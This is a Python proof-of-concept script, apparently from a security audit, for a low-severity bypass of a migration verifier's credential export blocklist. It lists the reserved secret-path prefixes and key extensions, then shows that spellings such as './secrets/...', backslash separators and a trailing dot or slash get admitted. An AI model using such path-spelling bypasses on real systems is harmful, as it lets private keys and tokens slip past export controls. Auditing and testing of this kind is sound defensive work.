#!/usr/bin/env python3
"""
SESS-05 (LOW) - `_is_forbidden_export_item` credential blocklist bypass via trivial path spelling.

Spec (SPEC-07 §2.1 class 3, SL-SERV-002): execution credentials are "STRICTLY EXCLUDED from export;
`dest_executor` MUST refuse any export item carrying ... a reserved secret path prefix
(`.seallink/`, `seallink-secrets/`, `secrets/`, `keys/`), or a secret key-file extension
(`.pem`, `.key`, ...) (`SERVICE_MIGRATION_INVALID`)".

Code (tools/seallink_verifier.py, `_is_forbidden_export_item`):
    p = str(item.get("path", "")).strip().lstrip("/").lower()
    if p.startswith(_FORBIDDEN_EXPORT_DIR_PREFIXES) or p.endswith(_FORBIDDEN_EXPORT_EXTENSIONS): ...
The verifier already normalises case, surrounding whitespace and leading "/" before matching, but
not dot segments ("./"), backslash separators, or a trailing "." / "/" after the extension. The
`MigrationInventory.items[].path` schema only forbids ".." segments and LF. So the SAME file in the
SAME reserved directory passes when spelled `./secrets/...`.

Controls: benign item ADMIT; `secrets/...`, `/secrets/...`, ` SECRETS/...`, `mail/dkim.pem` REFUSE.
Attack  : `./secrets/dkim-private-key`, `.//keys/wallet.dat`, `./.seallink/bearer-tokens.db`,
          `secrets\\smtp-relay-password`, `mail/dkim.pem.`, `mail/dkim.pem/` -> ADMIT in `stage`,
          and a full four-proof `activate` appends `migration-applied`.

Exit 0 iff the vulnerability reproduces.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "tools"))

import build_refusal_matrix as brm  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

H = brm._h32
G = brm.GENESIS_MAIN


def build(items: list[dict]) -> dict:
    """Complete, valid four-proof migration id/mail-host-a -> id/mail-host-b for holder id/alice."""
    fx = brm._base_invocation_fixture()
    K = fx["_keys"]
    now = fx["chain"]["now"]
    ch = fx["chain"]
    d_own, d_rcpt = brm._kp("poc-sess-05-dest-owner"), brm._kp("poc-sess-05-dest-receipt")
    d_pol, d_reg = {"kind": "key", "pk": d_own["comp"]}, {"txid": H("poc-sess-05-dest-reg"), "vout": 0}
    d_pin = {"name": "id/mail-host-b", "owner_policy": d_pol, "registration": d_reg}
    h_pin = {"name": "id/alice", "owner_policy": fx["_alice_owner_pol"], "registration": fx["_alice_reg"]}
    s_pin = {"name": "id/mail-host-a", "owner_policy": fx["_host_owner_pol"], "registration": fx["_host_reg"]}
    d_man = {"network": "main", "owner": "id/mail-host-b", "seq": 1, "type": "seallink-manifest/1",
             "service": {"actions": ["mail/read"], "endpoint": "https://mail-b.example.org", "receipt_key": d_rcpt["xonly"], "service_type": "mail"}}
    al_man = {**copy.deepcopy(fx["_alice_man"]), "providers": [{"label": "work", "provider": d_pin, "service_type": "mail"}], "seq": 2}
    mans = fx["bundle"]["manifests"]
    mans[sl.content_addr(d_man)] = d_man
    mans[sl.content_addr(al_man)] = al_man
    ch["names"]["id/mail-host-b"] = sv.make_name_history("id/mail-host-b", d_reg, d_pol, {"m": {"h": sl.content_addr(d_man), "s": 1}})
    ch["names"]["id/alice"] = sv.make_name_history(
        "id/alice", fx["_alice_reg"], fx["_alice_owner_pol"],
        {"link": {"grant": K["alice_gr"]["xonly"]}, "m": {"h": sl.content_addr(al_man), "s": 2}},
    )
    mid = H("poc-sess-05-migration-id")
    inv = {"holder_name": "id/alice", "items": items, "migration_id": mid, "service_type": "mail"}
    sha = sl.sha256(sl.jcs_encode(inv)).hex()
    jc = H("poc-sess-05-journal-commitment")
    m_p = {"dest_executor": d_pin, "genesis": G, "holder": h_pin, "inventory_sha256": sha, "issued_at": now, "journal_commitment": jc,
           "journal_pos": 1, "migration_id": mid, "network": "main", "outstanding_exposure": [], "service_type": "mail",
           "source_executor": s_pin, "type": "seallink-migration/1"}
    m_env = sl.sign_envelope(m_p, [K["host_rcpt"]["sk"]])
    assent = sl.sign_envelope(
        {"expires_at": now + 3600, "genesis": G, "issued_at": now - 10, "network": "main", "nonce": H("poc-sess-05-assent"), "party_id": "h",
         "party_name": "id/alice", "party_role": "holder", "target_id": sl.object_id(m_p), "target_type": "seallink-migration/1",
         "type": "seallink-assent/1"}, [K["alice_gr"]["sk"]])
    accept = sl.sign_envelope(
        {"genesis": G, "issuer": d_pin, "network": "main", "not_after": now + 3600, "not_before": now - 10, "seq": 1,
         "statement_kind": "migration-accept", "type": "seallink-statement/1",
         "subject": {"holder": h_pin, "inventory_sha256": sha, "migration_id": mid, "source_executor": s_pin}}, [d_rcpt["sk"]])
    pred = fx["bundle"]["grants"][0]["payload"]["revocation"]["seal"]
    fence = sl.sign_envelope(
        {"genesis": G, "issuer": s_pin, "network": "main", "not_after": now + 3600, "not_before": now - 10, "seq": 1,
         "statement_kind": "migration-fence", "type": "seallink-statement/1",
         "subject": {"dest_executor": d_pin, "holder": h_pin, "inventory_sha256": sha, "migration_id": mid,
                     "predecessor_grant_seals": [pred], "source_journal_commitment": jc, "source_journal_pos": 1}}, [K["host_rcpt"]["sk"]])
    ch["txs"][pred["txid"]]["outputs"]["0"]["spent_by_txid"] = H("poc-sess-05-pred-spend")
    ch["txs"][H("poc-sess-05-pred-spend")] = {"confirmed_height": 750002, "inputs": [sv.make_segwit_input(pred["txid"], 0)], "outputs": {}}
    return {"chain": ch, "manifests": mans, "migration": m_env, "assent": assent, "accept": accept, "d_pin": d_pin,
            "export_bundle": {"fencing_statement": fence, "inventory": inv, "source_journal_commitment": jc, "source_journal_pos": 1}}


def run(item: dict, mode: str) -> tuple[str, str | None, int]:
    m = build([item])
    v = sv.Tier1Verifier(enabled_modules=["core", "service-migration"])
    j = sv.FencedJournal.from_dict({"journal_id": H("poc-sess-05-journal")})
    r = v.verify_migration(
        m["migration"], m["export_bundle"], j, sv.ChainView(copy.deepcopy(m["chain"])), m["manifests"],
        holder_assent=m["assent"], dest_accept_stmt=m["accept"], local_executor_pin=m["d_pin"], mode=mode,
    )
    return r.verdict, r.refusal_code, len(j.entries)


def item(path: str, media_type: str = "application/octet-stream") -> dict:
    return {"media_type": media_type, "path": path, "sha256": H("poc-sess-05-blob:" + path), "size_bytes": "1704"}


def main() -> int:
    pos = run(item("mail/2026/msg-1.eml", "message/rfc822"), "stage")
    print(f"[positive control] {'mail/2026/msg-1.eml':38} stage -> {pos[:2]}")
    neg_paths = ["secrets/dkim-private-key", "/secrets/dkim-private-key", " SECRETS/dkim-private-key", "keys/wallet.dat",
                 ".seallink/bearer-tokens.db", "mail/dkim.pem", "mail/DKIM.PEM "]
    neg_ok = True
    for p in neg_paths:
        res = run(item(p), "stage")
        neg_ok &= res[:2] == ("REFUSE", "SERVICE_MIGRATION_INVALID")
        print(f"[negative control] {p!r:38} stage -> {res[:2]}")

    atk_paths = ["./secrets/dkim-private-key", ".//keys/wallet.dat", "./.seallink/bearer-tokens.db", "secrets\\smtp-relay-password",
                 "mail/dkim.pem.", "mail/dkim.pem/"]
    bypassed = []
    for p in atk_paths:
        res = run(item(p), "stage")
        if res[:2] == ("ADMIT", None):
            bypassed.append(p)
        print(f"[ATTACK]           {p!r:38} stage -> {res[:2]}   (spec-expected: REFUSE SERVICE_MIGRATION_INVALID)")

    act = run(item("./secrets/dkim-private-key"), "activate")
    print(f"[ATTACK]           {'./secrets/dkim-private-key'!r:38} activate (all 4 proofs) -> {act[:2]}, journal entries appended={act[2]}")

    if not (pos[:2] == ("ADMIT", None) and neg_ok):
        print("RESULT: controls did not behave as expected - inconclusive")
        return 2
    if "./secrets/dkim-private-key" in bypassed and act[:2] == ("ADMIT", None):
        print(f"RESULT: VULNERABLE - {len(bypassed)}/{len(atk_paths)} reserved-prefix / secret-extension spellings bypass the export blocklist")
        return 0
    print("RESULT: not reproduced")
    return 1


if __name__ == "__main__":
    sys.exit(main())
